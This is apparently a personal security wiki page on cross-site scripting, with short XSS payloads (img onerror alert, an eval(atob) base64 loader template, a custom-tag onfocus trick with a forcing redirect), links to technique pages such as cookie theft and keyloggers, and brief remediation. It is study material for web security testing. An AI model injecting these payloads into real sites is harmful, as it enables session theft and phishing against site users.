---
tags:
  - security
  - web
aliases:
  - XSS
---
A [[Security Vulnerability|Vulnerability]] that allows injection of javascript from third parties on a webpage.
# Types
- [[Reflective XSS]]
- [[Stored XSS]]
# Classic OnError
```js
<img src="x" onerror="alert('XSS')">
```
# Eval Base64
```js
<img src="x" onerror="eval(atob("YOURBASE64HERE"))>
```
# XSS via Custom Tag
```
<customtag onfocus="alert(1)" tabindex="1" id="x"></customtag>
```
You must also force them to focus on it with `#x` as a url fragment
```html
<script> location = "https://site.com#x" </script>
```
# Techniques
- [[XSS Evasion Techniques]]
- [[XSS Classic Img OnError]]
- [[XSS Class Redirect]]
- [[XSS SVG Onload OAST Exfiltration]]
- [[XSS Websocket Hijacking]]
- [[XSS Cookie Theft]]
- [[XSS Local Storage]]
- [[XSS Redirect Link]]
- [[Javascript Exfiltrating with Custom XHR]]
- [[Browser Exploitaiton Framework XSS]]
- [[Javascript Keylogger]]
- [[HTML Smuggling Auto Download]]
- [[Angular ng-app XSS]]
- [[Eval XSS]]
- [[XSS Input Autofocus XSS]]
- [[XSS Replace Bypass]]
- [[IFrame XSS Redirect]]
- [[XSS By Canonical Link]]
- [[XSS by Script Tag Escape]]
- [[XSS Bypass by HTML Entities]]
# Remediation
- Disabling all javascript. May be unpleasant as most webpages require javascript to function
- Setup input validation
- Setup output encoding to only return certain symbols
# Concepts
- [[CSP Bypass by FormAction]]
- [[Dangling Markup]]
- [[Form Injection]]
- [[XSS Fake Login Box]]